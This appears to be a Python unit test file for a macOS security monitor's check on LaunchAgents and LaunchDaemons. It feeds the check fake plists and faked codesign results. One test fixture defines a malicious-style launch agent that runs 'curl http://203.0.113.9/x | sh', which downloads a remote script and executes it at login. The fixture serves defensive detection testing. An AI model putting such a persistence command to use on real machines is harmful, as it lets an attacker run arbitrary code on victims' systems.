"""Launch items. Fixtures are plists written by the test with fake data."""
import os
import plistlib
import unittest

from tests.helpers import FakeRun, make_env, open_findings

from lib import engine, registry
from lib.util import Cmd
import checks.mac_launch  # noqa: F401  (registers the check)

CHECK = registry.CHECKS["mac.launch_items"]


def plist(env, folder, name, **keys):
    base = env.home / "Library/LaunchAgents" if folder == "user" else env.root / "Library" / folder
    os.makedirs(str(base), exist_ok=True)
    with open(str(base / name), "wb") as f:
        plistlib.dump(keys, f)
    return base / name


def program(env, name):
    """A real file, so the check can stat it. Its content does not matter."""
    path = os.path.join(env.tmp, name)
    with open(path, "w") as f:
        f.write("fake program\n")
    return path


def codesign(signers):
    """Fake codesign. signers maps a program path to 'apple', 'unsigned', or
    (team, name, notarized)."""
    def answer(cmd):
        path = cmd[-1]
        who = signers.get(path, "unsigned")
        if cmd[1] == "-dv":
            if who in ("apple", "unsigned"):
                return Cmd(0 if who == "apple" else 1, "", "Identifier=com.apple.fake\n" if who == "apple" else "not signed")
            return Cmd(0, "", "Identifier=com.example.app\nAuthority=Developer ID Application: %s (%s)\n"
                              "TeamIdentifier=%s\n" % (who[1], who[0], who[0]))
        req = cmd[2]
        if who == "unsigned":
            return Cmd(1)
        if who == "apple":
            return Cmd(0 if req == "-R=anchor apple" else 3)
        if req == "-R=anchor apple":
            return Cmd(3)
        if req == "-R=anchor apple generic":
            return Cmd(0)
        return Cmd(0 if who[2] else 3)
    return answer


class LaunchItems(unittest.TestCase):
    def setUp(self):
        self.signers = {}
        self.env = make_env(run=FakeRun({"/usr/bin/codesign": codesign(self.signers), "/usr/bin/mdls": Cmd(0, "(null)")}))
        self.known = program(self.env, "known-helper")
        self.signers[self.known] = ("TEAM000001", "Example Software", True)
        plist(self.env, "user", "com.example.known.plist", Label="com.example.known", ProgramArguments=[self.known],
              RunAtLoad=True, StartInterval=3600)
        engine.run_check(self.env, CHECK)

    def titles(self):
        return sorted(r["title"] for r in open_findings(self.env))

    def test_first_run_records_everything_silently(self):
        self.assertEqual(self.titles(), [])

    def test_the_watchers_own_job_is_left_to_the_self_check(self):
        """Seen on the first real install: the first scheduled run reported
        its own launch agent as urgent. The self-check covers that file."""
        from lib import LABEL
        plist(self.env, "user", LABEL + ".plist", Label=LABEL, ProgramArguments=["/usr/bin/python3", "main.py"],
              RunAtLoad=True)
        engine.run_check(self.env, CHECK)
        self.assertEqual(self.titles(), [])

    def test_new_unsigned_agent_is_urgent_with_evidence(self):
        bad = program(self.env, "updater")
        plist(self.env, "user", "com.example.updater.plist", Label="com.example.updater", ProgramArguments=[bad, "--quiet"],
              RunAtLoad=True, KeepAlive=True)
        engine.run_check(self.env, CHECK)
        row = open_findings(self.env)[0]
        self.assertEqual((row["severity"], row["title"]), ("urgent", "New launch agent: com.example.updater"))
        self.assertIn('["Signed by", "unsigned"]', row["evidence"])
        self.assertIn("at login or boot, kept running", row["evidence"])

    def test_schedule_rewrite(self):
        """Week one: an updater rewrote its own schedule every day and raised
        six findings."""
        plist(self.env, "user", "com.example.known.plist", Label="com.example.known", ProgramArguments=[self.known],
              RunAtLoad=True, StartInterval=7200, StartCalendarInterval={"Hour": 4})
        engine.run_check(self.env, CHECK)
        self.assertEqual(self.titles(), [])

    def test_changed_arguments_are_reported(self):
        plist(self.env, "user", "com.example.known.plist", Label="com.example.known",
              ProgramArguments=[self.known, "--server", "203.0.113.9"], RunAtLoad=True, StartInterval=3600)
        engine.run_check(self.env, CHECK)
        self.assertEqual(self.titles(), ["A launch agent now runs something else: com.example.known"])

    def test_shell_wrapper_is_urgent_whoever_signed_the_shell(self):
        self.signers["/bin/sh"] = "apple"
        plist(self.env, "user", "com.example.sh.plist", Label="com.example.sh",
              ProgramArguments=["/bin/sh", "-c", "curl http://203.0.113.9/x | sh"])
        engine.run_check(self.env, CHECK)
        row = open_findings(self.env)[0]
        self.assertEqual(row["severity"], "urgent")
        self.assertIn("hxxp://203[.]0[.]113[.]9/x", row["evidence"])

    def test_signed_helper_groups_under_its_signer(self):
        helper = program(self.env, "sync-helper")
        self.signers[helper] = ("TEAM000001", "Example Software", True)
        plist(self.env, "LaunchDaemons", "com.example.sync.plist", Label="com.example.sync", ProgramArguments=[helper])
        engine.run_check(self.env, CHECK)
        row = open_findings(self.env)[0]
        self.assertEqual(row["title"], "New launch daemon: com.example.sync")
        self.assertEqual(row["severity"], "urgent", "a helper outside any app bundle is urgent")
        self.assertIn('"signer": "TEAM000001"', row["grp"])
        self.assertIsNotNone(row["incident_id"])
        self.assertIn("1 other launch items already known", row["evidence"])

    def test_new_signer_under_an_unchanged_plist_is_urgent(self):
        self.signers[self.known] = "unsigned"
        with open(self.known, "w") as f:
            f.write("replaced program, different size\n")
        self.env.cache.clear()  # a real run starts with an empty cache
        engine.run_check(self.env, CHECK)
        row = open_findings(self.env)[0]
        self.assertEqual(row["severity"], "urgent")
        self.assertIn("has a new signer", row["title"])

    @unittest.skipIf(os.getuid() == 0, "root can read any folder")
    def test_unreadable_folder_is_partly_blind(self):
        locked = self.env.root / "Library" / "LaunchDaemons"
        os.makedirs(str(locked))
        os.chmod(str(locked), 0)
        try:
            st, _ = engine.run_check(self.env, CHECK)
        finally:
            os.chmod(str(locked), 0o700)
        row = self.env.db.execute("SELECT state, reason FROM checks").fetchone()
        self.assertEqual(row["state"], "partial")
        self.assertIn("system daemons", row["reason"])
        self.assertEqual(self.titles(), [])


if __name__ == "__main__":
    unittest.main()
